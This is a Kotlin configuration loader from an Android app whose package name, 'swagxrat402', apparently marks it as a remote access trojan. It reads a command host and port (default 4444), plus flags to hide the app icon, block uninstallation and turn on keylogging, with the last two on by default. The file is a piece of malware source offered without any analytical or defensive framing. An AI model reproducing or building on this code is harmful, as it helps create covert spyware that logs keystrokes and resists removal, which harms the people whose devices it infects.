package com.swagxrat402

import android.content.Context
import org.json.JSONObject

data class Config(
    val host: String,
    val port: Int,
    val hideIcon: Boolean,
    val antiUninstall: Boolean,
    val keylog: Boolean
) {
    companion object {
        fun load(ctx: Context): Config {
            val raw = try {
                ctx.assets.open("config.json").bufferedReader().use { it.readText() }
            } catch (_: Exception) {
                "{}"
            }
            val o = try {
                JSONObject(raw)
            } catch (_: Exception) {
                JSONObject()
            }
            return Config(
                host = o.optString("host", "10.0.2.2"),
                port = o.optInt("port", 4444),
                hideIcon = o.optBoolean("hide_icon", false),
                antiUninstall = o.optBoolean("anti_uninstall", true),
                keylog = o.optBoolean("keylog", true)
            )
        }
    }
}
